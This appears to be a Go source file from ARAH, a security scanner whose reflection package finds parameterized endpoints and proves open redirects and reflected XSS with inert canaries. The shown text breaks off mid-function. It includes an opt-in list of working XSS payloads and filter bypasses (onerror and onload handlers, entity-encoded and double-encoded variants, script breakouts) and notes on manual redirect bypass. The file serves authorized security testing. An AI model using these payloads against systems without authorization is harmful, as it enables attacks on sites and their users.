// Copyright (c) 2026 nullchalant - ARAH (https://github.com/nullchalant/arah)
// SPDX-License-Identifier: MIT

// Package reflect implements ARAH's Surface Reflection Method (SRM):
// harvest parameterized endpoints, send inert canaries, classify where the
// value lands, and prove open redirects / reflected XSS without executing
// JavaScript. GET-only; the caller's httpx client enforces scope and rate.
//
// Methodology: docs/METHODOLOGY-SURFACE-REFLECTION.md
package reflect

import (
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"html"
	"net/url"
	"regexp"
	"sort"
	"strings"

	"github.com/nullchalant/arah/internal/csp"
	"github.com/nullchalant/arah/internal/gf"
	"github.com/nullchalant/arah/internal/httpx"
	"github.com/nullchalant/arah/internal/model"
	"github.com/nullchalant/arah/internal/ui"
	"github.com/nullchalant/arah/internal/waf"
)

const (
	defaultMaxParams = 40
	defaultMaxPages  = 5
	// canaryHost is RFC 2606 reserved: it never resolves and cannot be phished.
	canaryHost = "arah.invalid"
)

var (
	formRe        = regexp.MustCompile(`(?is)<form\b([^>]*)>(.*?)</form>`)
	actionRe      = regexp.MustCompile(`(?is)\baction\s*=\s*["']([^"']*)["']`)
	methodRe      = regexp.MustCompile(`(?is)\bmethod\s*=\s*["']([^"']*)["']`)
	fieldNameRe   = regexp.MustCompile(`(?is)<(?:input|select|textarea)\b[^>]*\bname\s*=\s*["']([^"']+)["']`)
	linkRe        = regexp.MustCompile(`(?i)(?:href|src)\s*=\s*["']([^"'#]+)["']`)
	metaRefreshRe = regexp.MustCompile(`(?is)<meta[^>]+http-equiv\s*=\s*["']?refresh["']?[^>]*>`)
)

// DefaultParamWords are the reflection-prone names probed on every discovered
// path when parameter discovery is enabled (Arjun-lite). Kept small on purpose:
// the endpoint cap, not the wordlist, is the budget.
var DefaultParamWords = []string{
	"q", "s", "search", "query", "keyword", "keywords", "term", "text",
	"name", "username", "email", "comment", "message", "msg", "content",
	"body", "title", "subject", "id", "page", "view", "cat", "category",
	"tag", "lang", "locale", "url", "redirect", "next", "return", "callback",
}

// Input is everything the reflection pass needs from recon.
type Input struct {
	Base           string
	UA             string
	Routes         []string
	Sitemap        []string
	RootBody       []byte
	Seed           string   // full -u URL (path/query) treated as a seed endpoint
	URLs           []string // GAU/waybackurls/katana-style URL list (absolute)
	ParamWords     []string // parameter names to try on discovered paths; nil = off
	GF             []string // GF-style rule names to restrict probing to; nil = tag only
	XSSOnly        bool     // skip redirect probes; run the XSS pipeline only
	PayloadLevel   string   // "", "off", "basic", "advanced" (opt-in control testing)
	CustomPayloads []string // extra payloads; {{TOKEN}} is substituted
	MaxPayloads    int      // per-endpoint payload cap; 0 = 6
	MaxParams      int      // 0 = 40
	MaxPages       int      // 0 = 5
	UI             *ui.UI
}

// Stats summarises one reflection pass.
type Stats struct {
	Mode       string               // redirect+XSS | XSS-only
	Endpoints  int                  // parameterized endpoints harvested or discovered
	Discovered int                  // endpoints created by parameter guessing
	Tagged     int                  // endpoints carrying at least one GF tag
	Probes     int                  // reflection requests sent
	Skipped    int                  // state-changing parameters skipped
	Map        []model.SurfaceEntry // per-parameter reflection map (surface.json)
}

type endpoint struct {
	url    string // absolute URL carrying the parameter
	page   string // page it was harvested from
	param  string
	value  string
	source string   // harvested | guessed | imported
	tags   []string // GF-style pattern tags
}

// Run executes the harvested → canary → classify → prove pipeline.
func Run(c *httpx.Client, in Input) ([]model.Finding, Stats) {
	u := in.UI
	u.Phase("SURFACE REFLECTION", "harvest params · inert canary · redirect/XSS proof")

	token := newToken()
	eps, discovered := harvest(c, in, u)
	st := Stats{Endpoints: len(eps), Discovered: discovered}
	for _, ep := range eps {
		if len(ep.tags) > 0 {
			st.Tagged++
		}
	}
	if len(eps) == 0 {
		if len(in.GF) > 0 {
			u.Info("reflection: no endpoints matched GF pattern(s) %s", strings.Join(in.GF, ","))
		} else {
			u.Info("reflection: no parameterized endpoints discovered")
		}
		return nil, st
	}
	mode := "redirect+XSS"
	if in.XSSOnly {
		mode = "XSS-only"
	}
	st.Mode = mode
	u.Info("reflection: %d endpoint(s) · %d guessed · mode %s · canary %s", len(eps), discovered, mode, token)
	if len(in.GF) > 0 {
		u.Info("gf: restricted to %s · %d endpoint(s) matched", strings.Join(in.GF, ","), st.Tagged)
	} else if st.Tagged > 0 {
		u.Info("gf: %d endpoint(s) tagged with a bug-class pattern", st.Tagged)
	}
	if payloadsEnabled(in) {
		u.Info("payloads: level %q · %d custom · max %d per endpoint (opt-in, authorized only)",
			payloadLevel(in), len(in.CustomPayloads), maxPayloads(in))
	}

	var findings []model.Finding
	for i, ep := range eps {
		u.Bar(i, len(eps), ep.param)
		if unsafeParam(ep.param) {
			st.Skipped++
			continue
		}
		fs, entries, probes := probe(c, in, token, ep, u)
		st.Probes += probes
		st.Map = append(st.Map, entries...)
		for _, f := range fs {
			findings = append(findings, f)
			u.Hit(f.Severity, f.Title, f.URL)
		}
	}
	u.Bar(len(eps), len(eps), "complete")
	u.OK("reflection: %d probe(s) · %d finding(s) · %d skipped", st.Probes, len(findings), st.Skipped)
	return findings, st
}

// ---- stage 1: harvest ----

func harvest(c *httpx.Client, in Input, u *ui.UI) ([]endpoint, int) {
	base := in.Base
	maxParams := in.MaxParams
	if maxParams <= 0 {
		maxParams = defaultMaxParams
	}
	maxPages := in.MaxPages
	if maxPages <= 0 {
		maxPages = defaultMaxPages
	}

	seen := map[string]bool{}
	paths := map[string]string{} // lower(path) -> absolute page URL
	var eps []endpoint

	addPath := func(raw string) {
		uu, err := url.Parse(raw)
		if err != nil || uu.Hostname() == "" || !sameHost(base, uu) {
			return
		}
		if s := strings.ToLower(uu.Scheme); s != "http" && s != "https" {
			return
		}
		if assetPath(uu.Path) {
			return
		}
		p := uu.Path
		if p == "" {
			p = "/"
		}
		key := strings.ToLower(p)
		if _, ok := paths[key]; !ok {
			paths[key] = base + p
		}
	}

	addURL := func(raw, page, source string) {
		if len(eps) >= maxParams {
			return
		}
		uu, err := url.Parse(raw)
		if err != nil || uu.Hostname() == "" || !sameHost(base, uu) {
			return
		}
		if s := strings.ToLower(uu.Scheme); s != "http" && s != "https" {
			return
		}
		if assetPath(uu.Path) {
			return
		}
		tags := gf.MatchAny(uu.String(), in.GF)
		if len(in.GF) > 0 && len(tags) == 0 {
			return // -gf filter: only probe endpoints matching a requested rule
		}
		q := uu.Query()
		if len(q) == 0 {
			return
		}
		names := make([]string, 0, len(q))
		for k := range q {
			names = append(names, k)
		}
		sort.Strings(names)
		for _, name := range names {
			key := strings.ToLower(uu.Host+uu.Path) + "|" + strings.ToLower(name)
			if seen[key] {
				continue
			}
			seen[key] = true
			eps = append(eps, endpoint{url: uu.String(), page: page, param: name, value: q.Get(name), source: source, tags: tags})
			if len(eps) >= maxParams {
				return
			}
		}
	}

	// 1. Seed endpoint from -u, then imported URL lists (GAU / wayback / katana).
	if in.Seed != "" {
		addURL(in.Seed, base, "seed")
		addPath(in.Seed)
	}
	for _, raw := range in.URLs {
		addURL(raw, base, "imported")
		addPath(raw)
	}
	// 2. Route links already extracted by recon (may carry query strings).
	for _, r := range in.Routes {
		abs := base + r
		addPath(abs)
		if strings.Contains(r, "?") {
			addURL(abs, base, "harvested")
		}
	}
	// The root page is a page too (e.g. WordPress /?s=…, site search on home).
	addPath(base + "/")
	// 3. Site-advertised URLs.
	for _, s := range in.Sitemap {
		addURL(s, base, "harvested")
		addPath(s)
	}
	// 4. Root page forms + links.
	harvestHTML(base, in.RootBody, func(raw, page string) {
		addURL(raw, page, "harvested")
		addPath(raw)
	})

	// 5. Bounded same-host crawl for forms/links on a few more pages.
	pages := crawlCandidates(paths, maxPages)
	for i, p := range pages {
		if len(eps) >= maxParams {
			break
		}
		u.Bar(i, len(pages), "harvest "+p)
		resp, err := c.Get(p)
		if err != nil || masked(c, resp) {
			continue
		}
		if !isHTML(resp.Header.Get("Content-Type")) {
			continue
		}
		harvestHTML(p, resp.Body, func(raw, page string) {
			addURL(raw, page, "harvested")
			addPath(raw)
		})
	}
	if len(pages) > 0 {
		u.Bar(len(pages), len(pages), "harvest complete")
	}

	// 6. Parameter discovery: append common reflection names to known paths so
	// unlinked endpoints like /blog?q= are covered without a historical-URL feed.
	discovered := 0
	if len(in.ParamWords) > 0 && len(eps) < maxParams {
		keys := make([]string, 0, len(paths))
		for k := range paths {
			keys = append(keys, k)
		}
		sort.Strings(keys)
		// Word-outer, path-inner: the highest-value names (q, s, search…) reach
		// every path before the cap is spent on lower-value ones.
		for _, word := range in.ParamWords {
			word = strings.TrimSpace(word)
			if word == "" || unsafeParam(word) {
				continue
			}
			for _, k := range keys {
				before := len(eps)
				addURL(withParam(paths[k], word, "1"), paths[k], "guessed")
				discovered += len(eps) - before
				if len(eps) >= maxParams {
					break
				}
			}
			if len(eps) >= maxParams {
				break
			}
		}
	}
	return eps, discovered
}

// crawlCandidates returns a few same-host page URLs to crawl (root excluded —
// its body was already harvested).
func crawlCandidates(paths map[string]string, max int) []string {
	keys := make([]string, 0, len(paths))
	for k := range paths {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	var out []string
	for _, k := range keys {
		if len(out) >= max {
			break
		}
		if k == "/" {
			continue
		}
		out = append(out, paths[k])
	}
	return out
}

// harvestHTML extracts query-carrying links and GET-form field names.
func harvestHTML(page string, body []byte, add func(raw, page string)) {
	s := string(body)
	for _, m := range linkRe.FindAllStringSubmatch(s, -1) {
		ref := strings.TrimSpace(html.UnescapeString(m[1]))
		if ref == "" || strings.HasPrefix(ref, "#") {
			continue
		}
		lower := strings.ToLower(ref)
		if strings.HasPrefix(lower, "javascript:") || strings.HasPrefix(lower, "mailto:") ||
			strings.HasPrefix(lower, "data:") || strings.HasPrefix(lower, "tel:") {
			continue
		}
		if strings.HasPrefix(ref, "?") {
			base := page
			if i := strings.IndexByte(base, '?'); i >= 0 {
				base = base[:i]
			}
			add(base+ref, page)
			continue
		}
		add(resolve(page, ref), page)
	}

	for _, fm := range formRe.FindAllStringSubmatch(s, -1) {
		attrs, inner := fm[1], fm[2]
		if m := strings.ToLower(strings.TrimSpace(attrValue(methodRe, attrs))); m != "" && m != "get" {
			continue // GET-only tool
		}
		target := page
		if a := strings.TrimSpace(attrValue(actionRe, attrs)); a != "" {
			lower := strings.ToLower(a)
			if strings.HasPrefix(lower, "javascript:") || strings.HasPrefix(a, "#") {
				continue
			}
			target = resolve(page, a)
		}
		fields := fieldNameRe.FindAllStringSubmatch(inner, -1)
		for _, im := range fields {
			name := strings.TrimSpace(im[1])
			if name == "" {
				continue
			}
			add(withParam(target, name, "1"), page)
		}
	}
}

// ---- stage 2: canary + stage 3/4: classify + prove ----

func probe(c *httpx.Client, in Input, token string, ep endpoint, u *ui.UI) ([]model.Finding, []model.SurfaceEntry, int) {
	var (
		findings []model.Finding
		probes   int
	)
	base, ua := in.Base, in.UA
	entry := model.SurfaceEntry{URL: ep.url, Param: ep.param, Source: ep.source, GF: ep.tags}

	// Stage 2a: redirect canaries (skipped in XSS-only mode).
	if redirectish(ep.param) && !in.XSSOnly {
		for _, v := range []string{"https://" + canaryHost + "/" + token, "//" + canaryHost + "/" + token} {
			reqURL := withParam(ep.url, ep.param, v)
			resp, err := c.Get(reqURL)
			probes++
			if err != nil || masked(c, resp) {
				continue
			}
			var f model.Finding
			switch {
			case resp.Header.Get("Location") != "" && confirmedRedirect(resp.Header.Get("Location"), token):
				loc := resp.Header.Get("Location")
				entry.Context, entry.Redirect = "redirect", loc
				entry.Status, entry.Proof = resp.Status, "Location header points at the canary host"
				f = redirectFinding(base, reqURL, ua, resp.Status, loc, ep.param, false)
			case clientRedirect(resp.Body, token):
				entry.Context, entry.Redirect = "client-redirect", "client-side redirect sink"
				entry.Status, entry.Proof = resp.Status, "canary found in a meta-refresh/JS location sink"
				f = redirectFinding(base, reqURL, ua, resp.Status, "client-side redirect sink", ep.param, true)
			default:
				continue
			}
			entry.FindingID, entry.Severity = f.ID, f.Severity
			return []model.Finding{f}, []model.SurfaceEntry{entry}, probes
		}
	}

	// Stage 2b: plain-token canary for XSS (also covers redirect-shaped params).
	reqURL := withParam(ep.url, ep.param, token)
	resp, err := c.Get(reqURL)
	probes++
	if err != nil {
		entry.Context, entry.Encoding = "unknown", "none"
		entry.Proof = "detection request failed"
		return nil, []model.SurfaceEntry{entry}, probes
	}
	if masked(c, resp) {
		entry.Context, entry.Encoding = "unknown", "none"
		entry.Proof = "WAF/rate-limit masked — skipped"
		return nil, []model.SurfaceEntry{entry}, probes
	}
	entry.Status = resp.Status
	entry.ContentType = resp.Header.Get("Content-Type")
	entry.CSP = resp.Header.Get("Content-Security-Policy")
	// A cross-host redirect is usually SSO/login. ARAH refuses to follow it
	// (scope), so the reflection lives behind the auth wall — tell the operator.
	if host, ok := crossHostRedirect(base, resp); ok {
		entry.Context, entry.Encoding = "auth-required", "none"
		entry.Proof = "cross-host redirect to " + host + " — likely SSO/login; supply -cookie"
		return nil, []model.SurfaceEntry{entry}, probes
	}
	if indexFold(string(resp.Body), token) < 0 {
		entry.Context, entry.Encoding = "none", "none"
		entry.Proof = "canary not reflected"
		return nil, []model.SurfaceEntry{entry}, probes
	}
	if !isHTML(entry.ContentType) {
		entry.Context, entry.Encoding = "non-html", "none"
		entry.Proof = "canary reflected in a non-HTML response"
		return nil, []model.SurfaceEntry{entry}, probes
	}

	// Stage 4: inert proof — quote breakout + a harmless tag, no event handler.
	proofPayload := token + "\"'><b id=" + token + ">arah</b>"
	reqURL = withParam(ep.url, ep.param, proofPayload)
	resp, err = c.Get(reqURL)
	probes++
	if err != nil || masked(c, resp) {
		entry.Context, entry.Encoding = "unknown", "unknown"
		entry.Proof = "proof request failed or was masked"
		return nil, []model.SurfaceEntry{entry}, probes
	}
	entry.Status = resp.Status
	entry.ContentType = resp.Header.Get("Content-Type")
	entry.CSP = resp.Header.Get("Content-Security-Policy")
	body := string(resp.Body)

	var (
		kind     string
		ctx      string
		rawProof bool
	)
	if i := strings.Index(body, proofPayload); i >= 0 {
		kind = classify(resp.Body, i)
		rawProof = true
		entry.Context, entry.Encoding = kind, "raw"
		entry.Proof = "inert proof survived verbatim (quotes, >, <b>)"
	} else {
		ctx = "unknown"
		if j := indexFold(body, token); j >= 0 {
			ctx = classify(resp.Body, j)
		}
		entry.Context = ctx
	}

	// Comment/RCDATA: the proof can "survive" while remaining inert inside the
	// container, so injection is only proven by closing it and planting a
	// marker in normal HTML.
	if kind == "comment" || kind == "rcdata" || (ctx == "comment" || ctx == "rcdata") {
		container := kind
		if container == "" {
			container = ctx
		}
		entry.Context, entry.Encoding = container, "raw"
		if ok, bresp, bkind, burl := breakoutProof(c, ep, token, container, &probes); ok {
			kind, resp, reqURL = bkind, bresp, burl
			entry.Status = resp.Status
			entry.ContentType = resp.Header.Get("Content-Type")
			entry.CSP = resp.Header.Get("Content-Security-Policy")
			entry.Context, entry.Encoding = bkind, "raw"
			entry.Proof = "inert breakout survived (" + container + " → " + bkind + ")"
			rawProof = true
		} else {
			if payloadsEnabled(in) {
				if f, label, ok, _ := runLadder(c, in, ep, container, token, true, &probes); ok {
					entry.Encoding = "raw"
					entry.Proof = "ladder payload survived a filter (" +
						fingerprint(proofPayload, body, token) + "): " + label
					entry.FindingID, entry.Severity = f.ID, f.Severity
					return []model.Finding{f}, []model.SurfaceEntry{entry}, probes
				}
			}
			if !rawProof {
				entry.Encoding = "encoded"
				entry.Proof = "canary reflected; inert proof was encoded or filtered (" +
					fingerprint(proofPayload, body, token) + ")"
				return nil, []model.SurfaceEntry{entry}, probes
			}
			kind = container
		}
	}

	if !rawProof {
		// Filtered/encoded context: a decoder-aware ladder payload can still
		// prove a bypass (entity decode, double URL decode, case transforms).
		// It only counts when the full token-bearing payload reaches the body
		// in executable form, so escaping-only filters stay negative.
		if payloadsEnabled(in) {
			if f, label, ok, _ := runLadder(c, in, ep, ctx, token, true, &probes); ok {
				entry.Encoding = "raw"
				entry.Proof = "ladder payload survived a filter (" +
					fingerprint(proofPayload, body, token) + "): " + label
				entry.FindingID, entry.Severity = f.ID, f.Severity
				return []model.Finding{f}, []model.SurfaceEntry{entry}, probes
			}
		}
		entry.Encoding = "encoded"
		entry.Proof = "canary reflected; inert proof was encoded or filtered (" +
			fingerprint(proofPayload, body, token) + ")"
		return nil, []model.SurfaceEntry{entry}, probes
	}

	sev := severityFor(resp)
	switch kind {
	case "text", "attribute", "unquoted":
		f := xssFinding(base, reqURL, ua, ep.param, kind, resp, token, entry.Proof, sev)
		if lf, label, ok, tried := runLadder(c, in, ep, kind, token, false, &probes); ok {
			f = lf
			entry.Proof = "context payload reflected verbatim: " + label
		} else if tried > 0 {
			f.Description += fmt.Sprintf(" %d context payload(s) were filtered/encoded; manual bypass still required.", tried)
		}
		entry.FindingID, entry.Severity = f.ID, f.Severity
		findings = append(findings, f)
	case "attribute-url":
		f := manualURLFinding(base, reqURL, ua, ep.param, resp, token)
		if lf, label, ok, tried := runLadder(c, in, ep, kind, token, false, &probes); ok {
			f = lf
			entry.Proof = "URL-attribute payload reflected: " + label
		} else if tried > 0 {
			f.Description += fmt.Sprintf(" %d URL-scheme payload(s) were filtered/encoded; manual bypass may still work.", tried)
		}
		entry.FindingID, entry.Severity = f.ID, f.Severity
		findings = append(findings, f)
	case "script", "style":
		f := manualFinding(base, reqURL, ua, ep.param, kind, resp, token)
		if lf, label, ok, tried := runLadder(c, in, ep, kind, token, false, &probes); ok {
			f = lf
			entry.Proof = "script-context payload reflected: " + label
		} else if tried > 0 {
			f.Description += fmt.Sprintf(" %d script payload(s) were filtered/encoded; manual breakout still required.", tried)
		}
		entry.FindingID, entry.Severity = f.ID, f.Severity
		findings = append(findings, f)
	case "comment", "rcdata":
		f := manualFinding(base, reqURL, ua, ep.param, kind, resp, token)
		entry.FindingID, entry.Severity = f.ID, f.Severity
		findings = append(findings, f)
	}
	return findings, []model.SurfaceEntry{entry}, probes
}

// ---- context classification ----

// classify reports where idx falls in an HTML document.
func classify(body []byte, idx int) string {
	if idx <= 0 || idx > len(body) {
		return "text"
	}
	s := strings.ToLower(string(body[:idx]))
	if open := strings.LastIndex(s, "<!--"); open >= 0 && strings.LastIndex(s[open:], "-->") < 0 {
		return "comment"
	}
	for _, tag := range []string{"title", "textarea"} {
		if strings.LastIndex(s, "<"+tag) > strings.LastIndex(s, "</"+tag) {
			return "rcdata"
		}
	}
	for _, tag := range []string{"script", "style"} {
		if strings.LastIndex(s, "<"+tag) > strings.LastIndex(s, "</"+tag) {
			return tag
		}
	}
	lt := strings.LastIndex(s, "<")
	gt := strings.LastIndex(s, ">")
	if lt > gt {
		dq := strings.LastIndex(s, "\"")
		sq := strings.LastIndex(s, "'")
		q := dq
		if sq > q {
			q = sq
		}
		if q > lt {
			if urlAttribute(s[lt:q]) {
				return "attribute-url"
			}
			return "attribute"
		}
		if urlAttribute(s[lt:idx]) {
			return "attribute-url"
		}
		return "unquoted"
	}
	return "text"
}

// urlAttrRe captures the attribute name in a tag fragment ending at '='.
var urlAttrRe = regexp.MustCompile(`(?i)([a-z0-9:_-]+)\s*=\s*$`)

// urlAttribute reports whether the tag fragment ends in a navigable URL
// attribute (href/src/action/…), where a javascript: or data: value executes
// when the element is activated.
func urlAttribute(tagFragment string) bool {
	m := urlAttrRe.FindStringSubmatch(tagFragment)
	if len(m) < 2 {
		return false
	}
	switch strings.ToLower(m[1]) {
	case "href", "src", "action", "formaction", "data", "poster", "background",
		"dynsrc", "cite", "xlink:href", "codebase":
		return true
	}
	return false
}

// crossHostRedirect reports the host of a redirect that leaves scope — almost
// always an SSO/login wall that the caller must satisfy with -cookie.
func crossHostRedirect(base string, resp *httpx.Response) (string, bool) {
	switch resp.Status {
	case 301, 302, 303, 307, 308:
	default:
		return "", false
	}
	loc := strings.TrimSpace(resp.Header.Get("Location"))
	if loc == "" {
		return "", false
	}
	lu, err := url.Parse(loc)
	if err != nil || lu.Hostname() == "" {
		return "", false
	}
	bu, err := url.Parse(base)
	if err != nil {
		return "", false
	}
	if strings.EqualFold(lu.Hostname(), bu.Hostname()) {
		return "", false
	}
	return lu.Hostname(), true
}

// confirmedRedirect is true only when Location points at the canary host.
func confirmedRedirect(loc, token string) bool {
	if !strings.Contains(loc, token) {
		return false
	}
	lu, err := url.Parse(strings.TrimSpace(loc))
	if err != nil {
		return false
	}
	return strings.EqualFold(lu.Hostname(), canaryHost)
}

// clientRedirect looks for the canary in a meta-refresh or JS location sink.
func clientRedirect(body []byte, token string) bool {
	s := string(body)
	if !strings.Contains(s, token) {
		return false
	}
	for _, m := range metaRefreshRe.FindAllString(s, -1) {
		if strings.Contains(m, token) {
			return true
		}
	}
	lower := strings.ToLower(s)
	for _, sink := range []string{"window.location", "document.location", "location.href", "location.replace", "location.assign"} {
		off := 0
		for {
			i := strings.Index(lower[off:], sink)
			if i < 0 {
				break
			}
			i += off
			end := i + 240
			if end > len(s) {
				end = len(s)
			}
			if strings.Contains(s[i:end], token) {
				return true
			}
			off = i + len(sink)
		}
	}
	return false
}

// ---- findings ----

func redirectFinding(base, reqURL, ua string, status int, loc, param string, client bool) model.Finding {
	title := "Open redirect (CWE-601)"
	desc := "The parameter's value was used as a redirect target without host validation. " +
		"Manual bypass ideas: //host, https:/\\/host, host@target, percent-encoding, allowlist path tricks."
	if client {
		title = "Open redirect via client-side redirect (CWE-601)"
		desc += " The canary appeared in a meta-refresh/JS location sink; confirm in a browser."
	}
	return model.Finding{
		ID:          "open-redirect-" + slug(param),
		Title:       title,
		Severity:    model.SevMedium,
		Category:    "redirect",
		Target:      base,
		URL:         reqURL,
		Evidence:    fmt.Sprintf("Request: GET %s\nResponse: HTTP %d\nLocation/redirect sink: %s", reqURL, status, loc),
		Repro:       fmt.Sprintf("curl -sS -D- -o /dev/null -A '%s' '%s'", ua, reqURL),
		Description: desc,
		Source:      "arah",
	}
}

func xssFinding(base, reqURL, ua, param, kind string, resp *httpx.Response, token, proofNote string, sev model.Severity) model.Finding {
	evidence := fmt.Sprintf(
		"Request: GET %s\nResponse: HTTP %d · %s\nReflection context: %s\nProof: %s\nCSP: %s\n\n...%s...",
		reqURL, resp.Status, resp.Header.Get("Content-Type"), kind, proofNote, cspOrNone(resp), windowAround(resp.Body, token, 160),
	)
	return model.Finding{
		ID:       "reflected-xss-" + slug(param),
		Title:    "Reflected XSS — raw HTML injection (CWE-79)",
		Severity: sev,
		Category: "xss",
		Target:   base,
		URL:      reqURL,
		Evidence: evidence,
		Repro:    fmt.Sprintf("curl -sS -A '%s' '%s' | grep -F '<b id=%s'", ua, reqURL, token),
		Description: "The parameter is reflected into HTML without encoding; the inert proof string (" + kind +
			" context) survived verbatim. Manual PoC (not sent by ARAH): replace the proof value with a context-specific " +
			`payload such as "'><svg onload=alert(document.domain)> and verify in a browser. ` + cspNote(resp),
		Source: "arah",
	}
}

// manualURLFinding covers reflections inside a navigable URL attribute. The
// inert proof is not executable there, so this starts as a low manual-review
// finding; the opt-in ladder can upgrade it with a javascript:/data: payload.
func manualURLFinding(base, reqURL, ua, param string, resp *httpx.Response, token string) model.Finding {
	return model.Finding{
		ID:       "reflection-url-attribute-" + slug(param),
		Title:    "Reflected input in a URL attribute — javascript:/data: review (CWE-79)",
		Severity: model.SevLow,
		Category: "xss",
		Target:   base,
		URL:      reqURL,
		Evidence: fmt.Sprintf("Request: GET %s\nResponse: HTTP %d · %s\nContext: URL attribute (href/src/action/…)\nProof: %s\nCSP: %s\n\n...%s...",
			reqURL, resp.Status, resp.Header.Get("Content-Type"), "inert proof survived verbatim", cspOrNone(resp), windowAround(resp.Body, token, 160)+"\n\n"+cspNote(resp)),
		Repro: fmt.Sprintf("curl -sS -A '%s' '%s' | grep -F '%s'", ua, reqURL, token),
		Description: "The value is reflected inside a navigable URL attribute (href, src, action, formaction, …). " +
			"An inert proof does not execute there; a javascript: or data: value executes when a user activates the element " +
			"(click/navigation), so this needs manual or ladder confirmation (`-payloads basic|advanced`).",
		Source: "arah",
	}
}

func manualFinding(base, reqURL, ua, param, kind string, resp *httpx.Response, token string) model.Finding {
	return model.Finding{
		ID:       "reflection-review-" + slug(param),
		Title:    "Reflected input in " + kind + " context — manual review (CWE-79)",
		Severity: model.SevLow,
		Category: "xss",
		Target:   base,
		URL:      reqURL,
		Evidence: fmt.Sprintf("Request: GET %s\nResponse: HTTP %d · %s\nContext: %s\n\n...%s...",
			reqURL, resp.Status, resp.Header.Get("Content-Type"), kind, windowAround(resp.Body, token, 160)),
		Repro: fmt.Sprintf("curl -sS -A '%s' '%s' | grep -F '%s'", ua, reqURL, token),
		Description: "Input is reflected inside a raw-text element; a reflected <b> tag does not execute there. " +
			"Test string-breakout manually with a context-specific payload under the engagement's ROE.",
		Source: "arah",
	}
}

// ---- phase 2: opt-in payload ladder ----

func payloadsEnabled(in Input) bool {
	l := strings.ToLower(strings.TrimSpace(in.PayloadLevel))
	return l == "basic" || l == "advanced" || len(in.CustomPayloads) > 0
}

func payloadLevel(in Input) string {
	if l := strings.ToLower(strings.TrimSpace(in.PayloadLevel)); l != "" {
		return l
	}
	return "off"
}

func maxPayloads(in Input) int {
	m := in.MaxPayloads
	if m <= 0 {
		return 6
	}
	if m > 50 {
		return 50
	}
	return m
}

// candidate is one ladder payload. value is what goes into the query; raw
// means value is already percent-encoded and must be appended verbatim; enc
// marks entity-encoded payloads whose success requires the decoded form.
type candidate struct {
	value string
	raw   bool
	label string
	enc   bool
	fold  bool // match case-insensitively (payload defeated an uppercase transform)
}

func plainCand(s string) candidate  { return candidate{value: s, label: s} }
func entityCand(s string) candidate { return candidate{value: s, label: s, enc: true} }
func rawCand(human string) candidate {
	return candidate{value: doublePercent(human), raw: true, label: human}
}

// upperCand marks a payload whose letters are numeric entities, so an
// uppercase-transform filter cannot change it (lab 100).
func upperCand(human string) candidate {
	return candidate{value: human, label: human, fold: true}
}

// doublePercent encodes a value twice (labs that URL-decode input twice need
// the payload pre-encoded twice).
func doublePercent(s string) string {
	one := strings.ReplaceAll(url.QueryEscape(s), "+", "%20")
	return strings.ReplaceAll(url.QueryEscape(one), "+", "%20")
}

// payloadLadder returns the custom payloads plus the context-appropriate
// built-ins, capped per endpoint. Custom entries may use {{TOKEN}}. When the
// context was filtered (proof did not survive), bypass candidates are ordered
// first so the default cap does not spend every attempt on plain tags.
func payloadLadder(kind, token string, in Input, filtered bool) []candidate {
	if !payloadsEnabled(in) {
		return nil
	}
	var out []candidate
	for _, p := range in.CustomPayloads {
		p = strings.TrimSpace(strings.ReplaceAll(p, "{{TOKEN}}", token))
		if p == "" {
			continue
		}
		c := plainCand(p)
		if strings.Contains(p, "&lt;") || strings.Contains(p, "&#") {
			c.enc = true
		}
		out = append(out, c)
	}
	if l := strings.ToLower(strings.TrimSpace(in.PayloadLevel)); l == "basic" || l == "advanced" {
		if filtered && l == "advanced" {
			out = append(out, bypassCandidates(kind, token)...)
		}
		out = append(out, contextPayloads(kind, token, l)...)
	}
	out = dedupeCandidates(out)
	if m := maxPayloads(in); len(out) > m {
		out = out[:m]
	}
	return out
}

// bypassCandidates are the decoder/case/space bypasses worth trying first when
// a filter changed the inert proof.
func bypassCandidates(kind, token string) []candidate {
	call := "alert('" + token + "')"
	switch kind {
	case "text":
		return []candidate{
			entityCand(`&lt;img src=x onerror=` + call + `&gt;`),
			entityCand(`&#60;svg onload=` + call + `&#62;`),
			rawCand(`<svg onload=` + call + `>`),
			upperCand(`<img src=x onerror=` + entityLetters(`alert('`+token+`')`) + `>`),
			plainCand(`<svg onload=alert&#40;'` + token + `'&#41;>`),
			plainCand(`<sCript>` + call + `</sCript>`),
			plainCand(`<svg onload=` + call + `//`),
			plainCand(`<svg/onload=` + call + `>`),
		}
	case "attribute":
		return []candidate{
			entityCand(`&quot;><svg onload=` + call + `>`),
			plainCand(`'><img src=x onerror=` + call + `>`),
			plainCand(`" onmouseover=` + call + ` "`),
		}
	case "unquoted":
		return []candidate{
			plainCand(`/onmouseover=` + call),
			plainCand(` autofocus onfocus=` + call + ` x=`),
		}
	case "comment":
		return []candidate{
			entityCand(`--&gt;<svg onload=` + call + `&gt;`),
			rawCand(`--><svg onload=` + call + `>`),
		}
	case "rcdata":
		return []candidate{entityCand(`&lt;/title&gt;&lt;svg onload=` + call + `&gt;`)}
	case "script", "style":
		return []candidate{
			plainCand(`</script><svg onload=` + call + `>`),
			plainCand(`';` + call + `;//`),
			plainCand(`</style><svg onload=` + call + `>`),
		}
	}
	return nil
}

func dedupeCandidates(in []candidate) []candidate {
	seen := map[string]bool{}
	out := in[:0]
	for _, c := range in {
		key := fmt.Sprintf("%s|%s|%t|%t|%t", c.value, c.label, c.raw, c.enc, c.fold)
		if seen[key] {
			continue
		}
		seen[key] = true
		out = append(out, c)
	}
	return out
}

// contextPayloads is the lab-derived bypass matrix: basic payloads answer
// "does a context payload survive?", advanced variants add case, entity,
// double-encoding, and space/parenthesis bypasses from the PortSwigger XSS
// cheat sheet and the HackXpert RXSS ladder.
func contextPayloads(kind, token, level string) []candidate {
	call := "alert('" + token + "')"
	switch kind {
	case "text":
		p := []candidate{
			plainCand(`<svg onload=` + call + `>`),
			plainCand(`<img src=x onerror=` + call + `>`),
			plainCand(`<details open ontoggle=` + call + `>`),
			plainCand(`<iframe srcdoc="<script>` + call + `</script>">`),
		}
		if level == "advanced" {
			p = append(p,
				plainCand(`<sCript>`+call+`</sCript>`),
				plainCand(`<svg onload=`+call+`//`),
				plainCand(`<svg/onload=`+call+`>`),
				entityCand(`&lt;img src=x onerror=`+call+`&gt;`),
				entityCand(`&#60;svg onload=`+call+`&#62;`),
				plainCand(`<svg onload=alert&#40;'`+token+`'&#41;>`),
				upperCand(`<img src=x onerror=`+entityLetters(`alert('`+token+`')`)+`>`),
				rawCand(`<svg onload=`+call+`>`),
